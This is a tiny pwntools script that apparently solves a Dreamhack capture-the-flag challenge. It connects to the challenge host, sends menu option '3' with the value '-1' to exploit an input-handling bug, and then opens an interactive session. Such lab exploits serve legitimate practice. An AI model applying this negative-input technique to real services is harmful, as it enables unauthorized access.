from pwn import *

HOST, PORT = 'host3.dreamhack.games', 20616
r = remote(HOST, PORT)

r.sendafter(b'> ', b'3\n-1\n')
r.interactive()